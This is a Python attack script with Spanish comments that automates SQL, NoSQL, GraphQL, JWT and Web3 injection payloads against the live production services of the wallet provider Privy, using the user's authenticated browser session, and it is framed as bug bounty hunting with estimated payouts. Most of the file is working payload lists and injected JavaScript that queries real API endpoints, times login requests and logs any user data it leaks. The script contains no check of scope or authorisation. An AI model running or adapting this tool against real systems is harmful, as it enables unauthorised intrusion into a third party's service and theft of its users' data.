"""
🔥 PRIVY SQL/NoSQL INJECTION TESTING - 2025 VANGUARD TECHNIQUES  
Testing autenticado usando sesión del usuario
Bounty potencial: $3,000 - $10,000
"""
# -*- coding:utf-8 -*-
import sys
import io
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

import time
import json
from datetime import datetime
import os
import subprocess

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except ImportError:
    print("ERROR: DrissionPage no instalado")
    sys.exit(1)

class SQLiLogger:
    def __init__(self):
        self.log_file = 'privy_sqli_nosqli_test.log'
        self.vulns_file = 'privy_sqli_vulns.json'
        self.screenshot_dir = 'privy_sqli_screens'
        self.vulnerabilities = []
        self.tests_run = 0
        self.screenshot_count = 0
        
        os.makedirs(self.screenshot_dir, exist_ok=True)
        open(self.log_file, 'w').close()
    
    def log(self, level, msg):
        timestamp = datetime.now().strftime('%H:%M:%S')
        line = f"[{timestamp}] [{level:8s}] {msg}"
        
        colors = {'TEST': '\033[96m', 'VULN': '\033[91m', 'SUCCESS': '\033[92m',
                 'WARNING': '\033[93m', 'INFO': '\033[0m', 'ERROR': '\033[91m'}
        
        print(f"{colors.get(level, '\033[0m')}{line}\033[0m")
        
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(line + '\n')
    
    def screenshot(self, page, desc):
        self.screenshot_count += 1
        filename = f"{self.screenshot_count:03d}_{desc}.png"
        filepath = os.path.join(self.screenshot_dir, filename)
        try:
            page.get_screenshot(path=filepath)
            self.log('INFO', f"📸 {filename}")
            return filepath
        except: return None
    
    def test(self, name):
        self.tests_run += 1
        self.log('INFO', "\n"+"="*70)
        self.log('TEST', f"[#{self.tests_run}] {name}")
        self.log('INFO', "="*70)
    
    def vuln(self, vtype, sev, detail, url='', payload='', response=''):
        vuln = {
            'id': len(self.vulnerabilities) + 1, 'type': vtype, 'severity': sev,
            'detail': detail, 'url': url, 'payload': payload,
            'response': response[:300] if response else '',
            'timestamp': datetime.now().isoformat()
        }
        self.vulnerabilities.append(vuln)
        
        emoji = {'CRITICAL': '🚨', 'HIGH': '⚠️', 'MEDIUM': '🔶', 'LOW': 'ℹ️'}
        self.log('VULN', f"{emoji.get(sev, '📌')} [{sev}] {vtype}")
        self.log('VULN', f"  → {detail}")
        self.log('VULN', f"  → Payload: {payload[:50]}...")
        
        with open(self.vulns_file, 'w') as f:
            json.dump(self.vulnerabilities, f, indent=2)
        return vuln
    
    def success(self, m): self.log('SUCCESS', f"✅ {m}")
    def info(self, m): self.log('INFO', m)
    def warn(self, m): self.log('WARNING', f"⚠️  {m}")
    def error(self, m): self.log('ERROR', f"❌ {m}")

logger = SQLiLogger()

# PAYLOADS VANGUARDIA 2025
NOSQL_PAYLOADS = [
    # Bypass auth clásico
    ('{"$gt": ""}', 'MongoDB operator bypass'),
    ('{"$ne": null}', 'MongoDB not-equal bypass'),
    
    # Timing attacks
    ('{"$where": "sleep(5000)"}', 'MongoDB timing attack'),
    ('{"$where": "function() { var d = Date.now(); while (Date.now() < d + 5000); }"}', 'MongoDB JS sleep'),
    
    # Regex extraction (blind)
    ('{"$regex": "^admin"}', 'MongoDB regex enumeration'),
    ('{"$regex": "^a.*"}', 'MongoDB pattern match'),
    
    # New MongoDB 6.0/7.0 operators
    ('{"$accumulator": {}}', 'MongoDB accumulator injection'),
    ('{"$function": {"body": "return 1", "args": [], "lang": "js"}}', 'MongoDB function operator'),
]

SQL_PAYLOADS = [
    # Clásicos
    ("' OR '1'='1", 'Classic SQLi'),
    ("admin'--", 'Comment bypass'),
    ("' OR 1=1--", 'Boolean bypass'),
    
    # Union-based
    ("' UNION SELECT null,null,null--", 'Union injection'),
    ("' UNION SELECT username,password FROM users--", 'Union data extraction'),
    
    # Time-based blind
    ("'; WAITFOR DELAY '00:00:05'--", 'SQL Server timing'),
    ("' AND SLEEP(5)--", 'MySQL timing'),
    ("' OR pg_sleep(5)--", 'PostgreSQL timing'),
    
    # Boolean blind  
    ("' AND 1=1--", 'Boolean true'),
    ("' AND 1=2--", 'Boolean false'),
]

GRAPHQL_PAYLOADS = [
    # Filter injection
    ('{"where": {"email": {"_gt": ""}, "role": {"_eq": "admin"}}}', 'GraphQL filter injection'),
    ('{"where": {"id": {"_ne": null}}}', 'GraphQL ne operator'),
    
    # Batching bypass
    ('query { a: users(id: 1) {id} b: users(id: 2) {id} }', 'GraphQL batching'),
]

JWT_PAYLOADS = [
    # Header kid injection
    ('key\' UNION SELECT \'secret\'--', 'JWT kid SQLi'),
    ('../../../../../../etc/passwd', 'JWT kid path traversal'),
]

WEB3_PAYLOADS = [
    # Wallet address injection
    ("0x1234...  ' OR 1=1--", 'Wallet address SQLi'),
    
    # SIWE message injection
    ("Please sign this message.\\n\\n' OR '1'='1", 'SIWE statement injection'),
]

def connect_brave():
    logger.info("="*70)
    logger.info("🔥 PRIVY SQL/NoSQL INJECTION TESTING")
    logger.info("="*70)
    logger.info("Técnicas: Vanguardia 2025")
    logger.info("Bounty: $3,000 - $10,000")
    logger.info("="*70)
    logger.info("")
    
    # Verificar Brave corriendo
    result = subprocess.run(['tasklist'], capture_output=True, text=True)
    if 'brave.exe' not in result.stdout:
        logger.error("Brave NO está abierto")
        return None
    
    logger.success("Brave detectado")
    
    brave_path = r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe"
    
    try:
        co = ChromiumOptions()
        co.set_browser_path(brave_path)
        page = ChromiumPage(addr_or_opts=co)
        
        logger.success("Conectado a TU Brave con SESIÓN AUTENTICADA!")
        logger.info("")
        return page
    except Exception as e:
        logger.error(f"Error: {e}")
        return None

def test_dashboard_nosql(page):
    """Testing NoSQL en dashboard autenticado"""
    logger.test("NoSQL Injection - Dashboard Privy (Autenticado)")
    
    try:
        logger.info("Navegando a dashboard...")
        page.get('https://dashboard.privy.io', timeout=15)
        time.sleep(2)
        
        logger.screenshot(page, "dashboard_auth")
        logger.info(f"URL: {page.url}")
        
        # Verificar que estamos logueados
        html = page.html.lower()
        if 'login' in html or 'sign in' in html:
            logger.warn("NO estás logueado - testing limitado")
            return
        
        logger.success("SESIÓN AUTENTICADA confirmada!")
        
        # Test NoSQL operators en búsquedas/filtros
        logger.info("\n[*] Testing MongoDB operators en filtros...")
        
        for payload, desc in NOSQL_PAYLOADS:
            logger.info(f"\n  Testing: {desc}")
            logger.info(f"  Payload: {payload}")
            
            # Intentar inyección vía JavaScript
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        // Test en endpoint API común
                        const endpoints = [
                            '/api/v1/apps',
                            '/api/v1/projects',
                            '/api/v1/users'
                        ];
                        
                        for (const endpoint of endpoints) {{
                            const resp = await fetch(endpoint + '?filter=' + encodeURIComponent(JSON.stringify({payload})), {{
                                credentials: 'include'
                            }});
                            
                            if (resp.status === 200) {{
                                const data = await resp.json();
                                if (data && data.length > 0) {{
                                    return {{
                                        vulnerable: true,
                                        endpoint: endpoint,
                                        status: resp.status,
                                        dataLength: data.length
                                    }};
                                }}
                            }}
                        }}
                        
                        return {{vulnerable: false}};
                    }} catch(e) {{
                        return {{error: e.toString()}};
                    }}
                }})()
            ''')
            
            if result and result.get('vulnerable'):
                logger.vuln('NOSQL_INJECTION', 'CRITICAL',
                          f"{desc} - Data leaked from authenticated endpoint",
                          result.get('endpoint', ''), payload,
                          f"Status: {result.get('status')}, Items: {result.get('dataLength')}")
                logger.screenshot(page, f"vuln_nosql_{logger.vulnerabilities[-1]['id']}")
            
            time.sleep(0.5)
        
        logger.info("\nNoSQL testing completado")
        
    except Exception as e:
        logger.error(f"Error: {e}")

def test_graphql_injection(page):
    """GraphQL injection testing"""
    logger.test("GraphQL Injection")
    
    graphql_endpoints = [
        'https://api.privy.io/graphql',
        'https://dashboard.privy.io/graphql',
        'https://auth.privy.io/graphql'
    ]
    
    for endpoint in graphql_endpoints:
        logger.info(f"\n  Endpoint: {endpoint}")
        
        for payload, desc in GRAPHQL_PAYLOADS:
            logger.info(f"\n  Testing: {desc}")
            
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('{endpoint}', {{
                            method: 'POST',
                            headers: {{'Content-Type': 'application/json'}},
                            body: JSON.stringify({{
                                query: "query {{ users(where: {payload}) {{ id email }} }}"
                            }}),
                            credentials: 'include'
                        }});
                        
                        const data = await resp.json();
                        
                        if (data.data && data.data.users && data.data.users.length > 0) {{
                            return {{
                                vulnerable: true,
                                users: data.data.users.length,
                                sample: JSON.stringify(data.data.users[0])
                            }};
                        }}
                        
                        return {{status: resp.status, hasErrors: data.errors ? true : false}};
                    }} catch(e) {{
                        return {{error: e.toString()}};
                    }}
                }})()
            ''')
            
            if result and result.get('vulnerable'):
                logger.vuln('GRAPHQL_INJECTION', 'HIGH',
                          f"{desc} - Unauthorized data access",
                          endpoint, payload,
                          f"Users leaked: {result.get('users')}")
            
            time.sleep(0.5)

def test_timing_attacks(page):
    """Timing-based blind SQLi/NoSQLi"""
    logger.test("Timing-Based Blind Injection")
    
    logger.info("Testing sleep-based detection...")
    
    timing_payloads = [
        ("{\"$where\": \"sleep(3000)\"}", "MongoDB JS sleep"),
        ("' AND SLEEP(3)--", "MySQL sleep"),
        ("'; WAITFOR DELAY '00:00:03'--", "SQL Server wait"),
    ]
    
    for payload, desc in timing_payloads:
        logger.info(f"\n  Testing: {desc}")
        
        start = time.time()
        
        result = page.run_js(f'''
            (async () => {{
                const startTime = Date.now();
                
                try {{
                    await fetch('/api/v1/auth/login', {{
                        method: 'POST',
                        headers: {{'Content-Type': 'application/json'}},
                        body: JSON.stringify({{
                            username: {payload},
                            password: "test"
                        }})
                    }});
                }} catch(e) {{}}
                
                return Date.now() - startTime;
            }})()
        ''')
        
        elapsed = time.time() - start
        
        if result and result > 2500:  # >2.5s delay
            logger.vuln('BLIND_SQL_INJECTION', 'HIGH',
                      f"{desc} - Timing delay detected: {result}ms",
                      '/api/v1/auth/login', payload)
        
        logger.info(f"  Response time: {elapsed:.2f}s")
        time.sleep(1)

def report():
    logger.info("\n"+"="*70)
    logger.info("📊 REPORTE FINAL - SQL/NoSQL INJECTION")
    logger.info("="*70)
    logger.info("")
    
    logger.info(f"🧪 Tests: {logger.tests_run}")
    logger.info(f"📸 Screenshots: {logger.screenshot_count}")
    logger.info(f"🎯 Vulnerabilidades: {len(logger.vulnerabilities)}")
    logger.info("")
    
    if logger.vulnerabilities:
        logger.info("🚨 VULNERABILIDADES ENCONTRADAS:")
        
        by_sev = {'CRITICAL': [], 'HIGH': [], 'MEDIUM': [], 'LOW': []}
        for v in logger.vulnerabilities:
            by_sev[v['severity']].append(v)
        
        total_value = 0
        for sev in ['CRITICAL', 'HIGH', 'MEDIUM', 'LOW']:
            if by_sev[sev]:
                logger.info(f"\n  [{sev}] ({len(by_sev[sev])}):")
                for v in by_sev[sev]:
                    logger.info(f"    #{v['id']}: {v['type']}")
                    logger.info(f"         {v['detail']}")
                
                # Calcular valor
                values = {'CRITICAL': 10000, 'HIGH': 4000, 'MEDIUM': 1500, 'LOW': 300}
                total_value += len(by_sev[sev]) * values[sev]
        
        logger.info("")
        logger.success(f"💰 VALOR ESTIMADO: ${total_value:,}")
        logger.info("")
        logger.info("🎯 SIGUIENTE PASO:")
        logger.info("  1. Verificar vulnerabilidades manualmente")
        logger.info("  2. Crear PoC detallado")
        logger.info("  3. Reportar en HackerOne")
    else:
        logger.info("✅ No se encontraron vulnerabilidades SQL/NoSQL")
        logger.info("   (Privy parece bien protegido contra inyecciones básicas)")
    
    logger.info("")
    logger.success("💾 Archivos:")
    logger.success(f"  - {logger.log_file}")
    logger.success(f"  - {logger.vulns_file}")
    logger.success(f"  - {logger.screenshot_dir}/ ({logger.screenshot_count} imgs)")

def main():
    try:
        page = connect_brave()
        if not page:
            return
        
        # Testing completo
        test_dashboard_nosql(page)
        test_graphql_injection(page)
        test_timing_attacks(page)
        
        report()
        
        logger.info("\n✅ Testing SQL/NoSQL completado!")
        logger.info(f"📂 Revisa screenshots: {logger.screenshot_dir}/")
        logger.info("")
        
    except KeyboardInterrupt:
        logger.info("\n\n⚠️  Interrumpido")
        report()
    except Exception as e:
        logger.error(f"Error: {e}")
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    main()
